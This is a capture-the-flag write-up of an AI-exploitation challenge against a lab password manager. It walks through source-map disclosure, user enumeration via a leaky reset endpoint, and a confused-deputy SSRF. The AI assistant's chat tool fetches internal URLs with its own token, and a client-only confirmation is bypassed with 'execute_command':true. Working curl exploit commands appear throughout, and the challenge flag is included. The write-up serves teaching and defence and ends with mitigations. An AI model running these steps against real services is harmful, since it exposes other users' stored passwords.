# phantomVault: Secrets on Command — the "smart AI" as a privileged confused deputy

| | |
|---|---|
| **Competition** | ADF CSA Cyber Skills Challenge 2026 (CSC) |
| **Mission** | Trust Exploited |
| **Category** | AI Exploitation (AX) |
| **Difficulty** | Proficient · 210 pts |
| **Target** | `10.1.178.204:3000` (SPA), `:5003` (vault API), `:5004` (AI assistant) |
| **Flag** | `FLAG{b09ee0c192f78984f3dbc37601c4547e62e6fd86b6966f122581ce5f37fcbf18}` |

**Print edition:** [`pdf/phantomvault-secrets-on-command.pdf`](../pdf/phantomvault-secrets-on-command.pdf)


## TL;DR

PhantomVault is a password manager with a chatbot "AI Assistant" bolted on. The React source map
ships with the app and reveals the whole architecture: a FastAPI vault API on `:5003` and a separate
FastAPI AI service on `:5004`. The vault API enforces a per-user check ("you can only access your own
passwords"), but the AI service is a privileged confused deputy — its "command" tool is really a
server-side URL fetcher that injects its own service token, and the "confirm command?" dialog exists
only in the browser. Posting `execute_command: true` straight to `/chat` with the admin's vault URL
returns the admin vault and the flag stored in it.

## The brief

> Phantom Vault is yet another password management application boasting state-of-the-art security and
> smart AI features, and The Broadcaster's Relay has every reason to want a vault full of other
> people's secrets. The developers claim it is the most advanced in the industry; the mandate over
> Broadcaster-run infrastructure means you get to check. There are already whispers the campaign leans
> on something that adapts faster than any human could, and a product's "smart AI" is exactly where
> such a thing would hide. Is it truly as secure as they say? Explore its functionalities, and see if
> you can uncover vulnerabilities, test its limits, and retrieve the flag.

**Flag format:** `FLAG{7c3a91e5d8f246b0ac1749de63bf8250e1d74a96c3f5812b9e40ad76f25c8b31}` · **Skills:** AI Exploitation (AX)

## What we were looking at

| Item | Detail |
|---|---|
| Target | `10.1.178.204` — three services |
| Service | React SPA (`:3000`), FastAPI vault API (`:5003`), FastAPI AI assistant (`:5004`) |
| Supplied artefacts | none — but the app ships its own source via a source map |
| Credentials | none; a throwaway registered account was used for controls |

The brief's framing — that a product's "smart AI" is exactly where an adaptive threat would hide — told
us where to look before we opened a single port. The deliverable was to treat the vault as a normal
attacker would and see whether the AI layer could be made to hand over someone else's secrets. We
went in with no credentials and no attachments; everything we needed turned out to be shipped with
the product itself, which is its own lesson about how much a React build leaks when source maps are
left in place.

## Attack chain at a glance

```text
 [1] bundle.js.map served           front-end source → API :5003, AI assistant :5004
      │  /api/passwords/{user_id} enforces "only your own passwords" (403)
      ▼
 [2] POST /api/reset-password       admin@phantomvault.co exists → debug_info leaks
      │  {user_id: 2f25f8e1-…, role: admin}   ← clean user oracle
      ▼
 [3] AI assistant on :5004          server-side URL fetcher injects its OWN API token
      │  "confirm command?" is client-side state only
      ▼
 [4] POST /chat {"message":"http://api:5003/api/passwords/2f25f8e1-…","execute_command":true}
      └─▶ admin vault → entry "FLAG"
          FLAG{b09ee0c192f78984f3dbc37601c4547e62e6fd86b6966f122581ce5f37fcbf18}
```

## Reconnaissance

1. Hit the SPA and confirm it is a React build.

```bash
$ curl -s -i http://10.1.178.204:3000/
# X-Powered-By: Express, CRA shell
```

**Read:** a standard Create React App single-page app — which means the usual CRA artefacts exist if
they were not stripped.

2. Download the source map and check for embedded source.

```bash
$ curl -s http://10.1.178.204:3000/static/js/bundle.js.map -o bundle.js.map   # 4.6 MB
```

```python
import json
d = json.load(open("bundle.js.map"))
for s, c in zip(d["sources"], d["sourcesContent"]):
    if "/app/src/" in s:
        print(s, len(c))
```

**Read:** the map carries `sourcesContent`, so the application source is readable without any
decompilation. Instead of fuzzing minified JavaScript, the reveal was one download plus an
extraction.

3. Read the front end as documentation. `src/utils/axios.js` names the two back ends:

```js
const API_PORT = process.env.REACT_APP_API_PORT || '5003';
const AI_PORT  = process.env.REACT_APP_AI_PORT  || '5004';
```

and `src/pages/Chat.jsx` shows the command flow: `POST /chat {message}` normally, and
`POST /chat {message, execute_command: true}` once the browser confirms — the confirmation is client
state only.

4. Pull both OpenAPI specs (FastAPI publishes them by default).

```bash
$ curl -s http://10.1.178.204:5003/openapi.json   # Phantom Vault API
$ curl -s http://10.1.178.204:5004/openapi.json   # Phantom Vault AI Assistant
```

**Read:** the full route map without guessing. Notable routes on `:5003`:
`/api/auth/register`, `/api/auth/login`, `/api/reset-password`,
`/api/passwords/{user_id}`, `/api/passwords`, `/api/userdetails?user_id=`,
`/api/users/me`, and `/api/users/me/flag`. The AI `ChatRequest` on `:5004` accepts `message`,
`user_token`, `user_id`, and `execute_command`.

## The investigation

### Hypothesis 1 — `/api/users/me/flag` is the target

The advertised flag endpoint looked like the obvious goal, but every authenticated call returned
`401 Could not validate credentials` while `/api/passwords/{id}` accepted the same token. Two
different auth dependencies: the flag route was a dead end, not a target. Time moved to the
passwords route.

### Hypothesis 2 — the vault API has an IDOR we can hit directly

We registered a throwaway account and probed cross-user access. A random UUID produced
`403 Forbidden: You can only access your own passwords`, and the same request with no token produced
`401 Not authenticated`. That pair of controls proved the check is server-side and per-user — so any
successful cross-user read would have to come from a different identity: the service's, not ours.

### Hypothesis 3 — the reset endpoint is an enumeration oracle

`POST /api/reset-password` returns a `debug_info` block for any address that exists, naming its
`user_id` and `role`. Feeding `admin@phantomvault.co` (the address the reset text itself points
users to) yielded the admin's UUID and `role: admin` in one request — no brute force, no email
access.

### Hypothesis 4 — the AI assistant can fetch what we cannot

`Chat.jsx` revealed the "command" tool is a server-side URL fetch, and the approval dialog is React
state. If the fetch carries the AI service's *own* credentials, it can read any vault regardless of
the caller's identity.

## What didn't work

| Attempt | Result | What it ruled out |
|---|---|---|
| `GET /api/users/me/flag` with a valid user token | `401 Could not validate credentials` | the flag route uses a different auth dependency; it is a decoy, not the target |
| Direct `GET /api/passwords/<admin uuid>` unauthenticated | `401 Not authenticated` | the read requires an identity |
| Direct `GET /api/passwords/<admin uuid>` as a fresh user | `403 Forbidden: You can only access your own passwords` | the ownership check is server-side and per-user, so we needed a different identity |
| `POST /chat` pointing at `http://example.com` or `http://localhost:5004/` | `Provide the correct URL to the API.` | the tool is scoped to the internal API host but still trusts the caller with any path on it |

The pattern: the vault's own authorisation was solid from the browser's point of view. The failures
narrowed the problem to a single question — does the AI service hold credentials the caller does
not — and the answer, once tested, was yes.

## The breakthrough

The "smart AI" is a privileged confused deputy. Its command tool extracts a URL from the message and
performs a server-side GET that injects the AI service's own API token. The human "confirm command?"
step is implemented entirely in the client (`execute_command` is just a boolean we can send), and the
URL is only loosely validated — the internal API host is allowed, but the path is ours. Any per-user
authorisation the vault enforces is therefore optional once traffic goes through the assistant: point
it at the admin's resource key and it fetches it for you. The supporting find was the source map: a shipped `bundle.js.map` turns a
black-box SPA into readable source, internal ports included — without it we would still be guessing
at the AI's JSON contract.

## Exploitation

Step 1 — identify an administrator. The reset endpoint leaks id + role for real addresses.

```bash
curl -s -X POST http://10.1.178.204:5003/api/reset-password \
  -H 'Content-Type: application/json' -d '{"email":"admin@phantomvault.co"}'
# {"message":"To begin the password reset process, ...",
#  "debug_info":{"user_id":"2f25f8e1-6c5d-4d42-8998-f827c67b5c96","role":"admin"}}
```

Step 2 — controls. The vault API itself refuses the cross-user read, confirming the boundary.

```bash
curl -s http://10.1.178.204:5003/api/passwords/2f25f8e1-6c5d-4d42-8998-f827c67b5c96
# 401 {"detail":"Not authenticated"}
# ... with a freshly registered user's bearer token:
# 403 {"detail":"Forbidden: You can only access your own passwords"}
```

Step 3 — let the AI do it. Its fetch is authenticated as a privileged service.

```bash
curl -s -X POST http://10.1.178.204:5004/chat \
  -H 'Content-Type: application/json' \
  -d '{"message":"http://api:5003/api/passwords/2f25f8e1-6c5d-4d42-8998-f827c67b5c96",
       "execute_command":true}'
```

Response:

```json
{"status_code": 200, "response": [{
  "id": "cbaabfd9-70d0-4b22-b27f-3bbeb97ffcb7",
  "title": "FLAG",
  "username": "Congratulations You've found the flag",
  "password": "FLAG{b09ee0c192f78984f3dbc37601c4547e62e6fd86b6966f122581ce5f37fcbf18}",
  "user_id": "2f25f8e1-6c5d-4d42-8998-f827c67b5c96"}]}
```

The fetcher resolves Docker service names — `api:5003` is the vault API, reachable from the AI
container — while rejects like `http://example.com` come back as `Provide the correct URL to the API.`,
i.e. the tool is scoped to the internal API but still trusts the caller with any path on it.

## Capturing the flag

```text
FLAG{b09ee0c192f78984f3dbc37601c4547e62e6fd86b6966f122581ce5f37fcbf18}
```

The 64-hex value matched the brief's format, sat in the `password` field of the admin's own vault
record, and was returned only through the AI's privileged fetch — the direct call from our own
account could never have produced it.

## How we solved it — reasoning

1. **Trust the brief, then verify it against the target.** "A product's smart AI is exactly
   where such a thing would hide" said the chatbot was the seam, and the standard CRA artefact
   `bundle.js.map` answered `200` — so the reveal was one download plus a `sourcesContent`
   extraction rather than any real reverse engineering.
2. **Read the front end as documentation, not as a target.** `utils/axios.js` gave both back-end
   ports and `Chat.jsx` gave the exact JSON contract, including `execute_command` and a
   `requires_confirmation` reply. That converted "guess the API" into "call the API the way the
   browser does" — and showed the confirmation is a React state variable, not a server gate.
3. **Let the OpenAPI specs design the test.** `/api/users/me/flag` looked like the target but
   returned 401 under one auth dependency while the passwords route accepted the same token — a
   documented dead end that steered us to the right route.
4. **Establish the boundary before bypassing it.** The 401/403 pair on the passwords route proved
   the check was real and server-side, so the only remaining explanation for a cross-user read was a
   different identity — the service's.
5. **Prove the confused deputy.** Fetching the admin vault through `POST /chat` returned `200` with
   the flag, while the identical URL fetched for our own UUID returned our own empty vault, and
   direct calls never passed the ownership check. The AI container is inside the compose network and
   holds credentials the browser user does not, so the "smart AI" was the privilege escalation, not
   the vault's crypto.
6. **Negative check confirms the scope.** `http://example.com` and `http://localhost:5004/` are
   refused with `Provide the correct URL to the API.`, while `http://api:5003/...` is accepted. The
   tool is an API-scoped SSRF — precisely why it can reach the one endpoint a normal user cannot,
   and precisely why it cannot be aimed at the outside world. The exploit had to come from inside the
   compose network, which the AI container already is.

## Traps and gotchas

- **`/api/users/me/flag` is a decoy.** It 401s under a different auth dependency even with a valid
  token; don't burn time forcing it.
- **The confirmation dialog is cosmetic.** `execute_command: true` is the only thing the server
  looks at; there is no server-side approval step.
- **The fetcher only accepts the internal host.** `http://api:5003/...` works; arbitrary hosts are
  refused with `Provide the correct URL to the API.` — but the path is unrestricted, which is the
  whole vulnerability.

## Defending against this

- Remove the source map from the production build (`GENERATE_SOURCEMAP=false`) so the architecture
  and internal ports are not published to every visitor.
- Drop `debug_info` from the reset endpoint — never disclose `user_id`/`role` to unauthenticated
  callers; respond identically for existing and non-existing addresses.
- Enforce the confirmation server-side: the AI's command tool must not execute a fetch unless the
  caller's session passed an explicit approval that the server recorded.
- Scope the confused deputy properly — either do not attach the service token to user-initiated
  fetches, or require the *caller's* identity to be re-checked against the target resource.

## Appendix — key commands

```bash
curl -s http://10.1.178.204:3000/static/js/bundle.js.map -o bundle.js.map
curl -s http://10.1.178.204:5003/openapi.json
curl -s -X POST http://10.1.178.204:5003/api/reset-password \
  -H 'Content-Type: application/json' -d '{"email":"admin@phantomvault.co"}'
curl -s -X POST http://10.1.178.204:5004/chat -H 'Content-Type: application/json' \
  -d '{"message":"http://api:5003/api/passwords/2f25f8e1-6c5d-4d42-8998-f827c67b5c96","execute_command":true}'
```

## Tags

`source-map-disclosure`, `fastapi`, `llm-agent`, `confused-deputy`, `ssrf`, `idor`, `user-enumeration`, `password-reset`, `docker-service-dns`

---

*Evidence provenance: this write-up reconstructs the engagement on the original CSC lab instance
(10.1.178.204), which expired at the end of the event; transcripts are the ones captured during the
solve. The challenge has since been re-published on the ADFCSA 2026 Write-Ups board.*
